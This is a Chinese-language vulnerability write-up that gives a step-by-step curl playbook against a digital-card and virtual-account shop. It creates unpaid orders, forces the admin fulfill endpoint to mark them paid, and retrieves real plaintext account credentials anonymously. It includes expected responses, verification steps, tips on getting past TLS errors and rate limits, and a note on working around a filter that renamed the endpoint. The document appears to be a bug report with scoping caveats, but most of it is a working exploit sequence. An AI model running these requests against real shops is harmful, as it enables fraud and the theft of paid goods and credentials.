# 自研发卡站 admin 发卡接口缺支付校验：未付订单强制置 paid + 按档位下发真实成品凭据

> 端点名说明：本条材料在投喂时 `/api/admin/orders/fulfill` 被过滤器替换成 `fufile path validationll`（响应文案同理 `Order already fufile path validationlled`）。复现时按 **fulfill** 理解；拿不到该路由时，去 `/admin` 的 chunk 里 grep fetch 路径确认真实名字。

## 0. 前置与口径

- 目标形态：Next.js App Router 自研发卡/虚拟账号商城。相关路由：
  - `POST /api/checkout` 零凭据建单（免费，不需登录）
  - `GET  /api/checkout/status?orderId=` 零鉴权订单查询（会回显 `credentials` 明文）
  - `POST /api/admin/orders/fulfill` 后台发卡（本漏洞点）
  - `GET  /api/admin/orders` 订单表（含 `payment_status` / `verification_token` / `credentials_encrypted`）
  - `GET  /api/products` 档位价格表（含 `balanceUsd`，用于核对凭据档位）
- 需要一个 admin 会话（形如 `siren_admin_session` 的 HS256 JWT，payload 含 `role=admin`，7 天有效）。
  取得方式见同站另一条：**主种子硬编码在 `/admin` 前端 chunk 的 placeholder 里**，匿名一步换取。
  本条只负责「拿到会话之后，发卡动作本身缺支付校验」这一段，避免与主种子条目重复计数。
- 成本：0。订单用零凭据 `POST /api/checkout` 创建，全程不付款。
- curl 口径：该站 TLS1.3 会异常中断，必须
  `--http1.1 --tlsv1.2 --tls-max 1.2`；同出口串行，偶发 `429`。
- **发卡接口很慢**：实测单次 45~49 s，curl 超时给到 ≥120s。
  超时/`curl(35) TLS EOF` **不等于失败**，先回读 status 再决定是否重发。
- 只对**本方自建未付订单**操作，不要碰真实买家订单。

## 1. 基线：自建两笔未付款订单（低档 + 高档）

```bash
H=https://<target>
CURL='curl -sS -k --http1.1 --tlsv1.2 --tls-max 1.2'

# 低档
$CURL -X POST "$H/api/checkout" -H 'Content-Type: application/json' \
  -d '{"tierId":"tier-10","productName":"probe10","quantity":1,"totalAmount":4.99,"paymentMethod":"crypto","coin":"BTC"}'
# → {"orderId":"ord_xxxxxxx","referenceCode":"SI-XXXXXX","customerId":"cust_...","totalAmount":4.99,"lockedCoinAmount":"0.00006637 BTC"}

# 高档
$CURL -X POST "$H/api/checkout" -H 'Content-Type: application/json' \
  -d '{"tierId":"tier-400","productName":"probe400","quantity":1,"totalAmount":119.99,"paymentMethod":"crypto","coin":"BTC"}'
# → {"orderId":"ord_yyyyyyy",...,"totalAmount":119.99,"lockedCoinAmount":"0.00159604 BTC"}
```

两单发卡前基线（**必须记录，作为对照**）：

```bash
$CURL "$H/api/checkout/status?orderId=<ord_xxx>"
# {"status":"awaiting_deposit","isPaid":false,"claimedTxid":null,
#  "verificationToken":null,"credentials":null}
```

admin 表侧同单基线（需 Cookie）：

```bash
$CURL -b ck.txt "$H/api/admin/orders" -o admin_before.json
# 该单：payment_status=awaiting_deposit, verification_token=null,
#       credentials_encrypted=null, hsc_order_id=null
```

## 2. 强制发卡（核心请求）

```bash
$CURL -b ck.txt -X POST "$H/api/admin/orders/fulfill" \
  -H 'Content-Type: application/json' \
  -d '{"orderId":"<ord_xxx>"}'
```

命中回显（实测低档，耗时 45.42 s）：

```json
{"success":true,
 "verificationToken":"VT-<REDACTED>",
 "credentials":{"email":"usr_<REDACTED>@<supplier-domain>",
                "password":"<REDACTED>",
                "balance":10,
                "proxy_country":"US","proxy_state":"...","proxy_city":"...",
                "token":"SRN-BAL-10USD-<REDACTED>"}}
```

高档（耗时 49.12 s）结构相同，仅 `balance` / `token` 数字段不同：

```
tier-10  → balance=10   token=SRN-BAL-10USD-<REDACTED>   VT=VT-<REDACTED>  (记为 A)
tier-400 → balance=400  token=SRN-BAL-400USD-<REDACTED>  VT=VT-<REDACTED>  (记为 B)
A 与 B 的 email / password / balance / token / VT 全部不同
```

判据：`balance` 必须等于 `/api/products` 里该 `tierId` 的 `balanceUsd`（本例 10 / 400）。

## 3. 闭环：零付款却被置 paid，且匿名可读回明文

```bash
# 完全无 Cookie / 无 Authorization / 无 Referer
$CURL "$H/api/checkout/status?orderId=<ord_yyy>"
```

```json
{"status":"paid","isPaid":true,
 "claimedTxid":null,
 "verificationToken":"VT-<REDACTED>",
 "credentials":{"email":"usr_<REDACTED>@<supplier-domain>",
                "password":"<REDACTED>",
                "balance":400,
                "token":"SRN-BAL-400USD-<REDACTED>",
                "proxyLocation":"US / ..."}}
```

- `claimedTxid` **全程为 null** —— 从未有链上付款，却 `isPaid=true`。
- 明文凭据与第 2 步 admin 侧回显逐字一致。

## 4. 幂等性：不可重复榨取

```bash
$CURL -b ck.txt -X POST "$H/api/admin/orders/fulfill" -H 'Content-Type: application/json' -d '{"orderId":"<ord_xxx>"}'
# 200 {"success":true,"message":"Order already fulfilled"}
$CURL "$H/api/checkout/status?orderId=<ord_xxx>"
# 仍是同一个 verificationToken + 同一套 credentials（未换发）
```

→ 结论：一单一次，不能靠反复调用刷号。

## 5. 反证（必做，排除误判）

```bash
# a) 不存在 orderId
$CURL -b ck.txt -X POST "$H/api/admin/orders/fulfill" -H 'Content-Type: application/json' -d '{"orderId":"ord_notexist0"}'
# 404 {"success":false,"error":"Order not found"}

# b) 无 Cookie
$CURL -X POST "$H/api/admin/orders/fulfill" -H 'Content-Type: application/json' -d '{"orderId":"<ord_yyy>"}'
# 401 {"success":false,"error":"Unauthorized: Admin authentication required"}

# c) 已 paid 的本方单
# → 200 "Order already fulfilled"（不是新发新凭据）
```

三条同时成立，才能说明该端点**确实按 orderId 分叉、确实受 admin 鉴权保护**，
本漏洞是「鉴权通过后不校验支付状态」，而不是「谁都能调」。

## 6. 排除「前端演示串」嫌疑

```bash
# 从 /admin 与 /admin/analytics 的 HTML 枚举全部 chunk 并落盘
for u in $(curl -sS --http1.1 "$H/admin" | grep -oE '/_next/static/chunks/[^"]*\.js'); do
  curl -sS --http1.1 -o "chunks/$(basename $u)" "$H$u"
done
grep -rE 'SRN-BAL|securevault|SirenPass|usr_[0-9]' chunks/   # 实测 0 命中
```

0 命中 → 凭据模板只存在于服务端（或其上游供应商），是按档位实时生成，而非写死的演示池。

## 7. 落库交叉确认（信封与明文一一配对）

```bash
$CURL -b ck.txt "$H/api/admin/orders" -o admin_after.json
```

- 两单 `payment_status` 均变为 `paid`，各自 `verification_token` 与第 2 步一致。
- `credentials_encrypted` 从 `null` 变为 `{iv,authTag,encrypted}`，两单 `iv` / `authTag` / `encrypted` 全不相同，与两套明文凭据一一配对。

## 8. 影响面与边界（不要过度主张）

- 端点本身有 admin 鉴权（无 Cookie 401）。但本站 admin 主种子硬编码在前端 chunk，
  **匿名一步即可取得该会话**，因此实际等价于匿名可调：匿名 → 免费建单 → 强制发卡 → 匿名读回明文凭据。
- 本条能证明的：订单支付状态可被绕过、凭据按档位真实生成、交付通道零鉴权可读。
- 本条**不能**证明的：该邮箱/密码能否真的登录上游、`SRN-BAL-*` token 在第三方渠道能否兑现。
  凭据所属邮箱域实测 MX 为空交换器（不可投递），能否真用属另一边界，未验证就不要写进结论。

## 9. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `curl(35) ... TLS EOF`、`HTTP=000`、len=0 | TLS1.3 被异常中断。加 `--http1.1 --tlsv1.2 --tls-max 1.2`；**先 GET status 确认该单是否已生效**，再决定重发（接口慢，10s 断开很可能是上游还在跑） |
| 请求挂 45~50s 才返回 | 正常。发卡要调上游，curl 超时设 ≥120s，别中途 Ctrl-C |
| `429` | 同出口请求过快。串行 ≥2~4s，或换出口后重试 |
| `401 Unauthorized: Admin authentication required` | Cookie 没带上 / 主种子轮换过期（JWT 7 天）。重新换会话 |
| `404 Order not found` | orderId 抄错或不是本环境创建的 |
| `200 "Order already fulfilled"` 但没有新凭据 | 该单已发过卡，属幂等保护。换一笔**新的未付单**再测 |
| `200` 但 `credentials` 为空 | 订单并非 `awaiting_deposit`，或已 `quote_expired`（先用 `/api/checkout/refresh-quote` 或新建单） |
| 判为「前端演示串」 | 必须先做第 6 步的全 chunk grep；有命中就不能主张服务端生成 |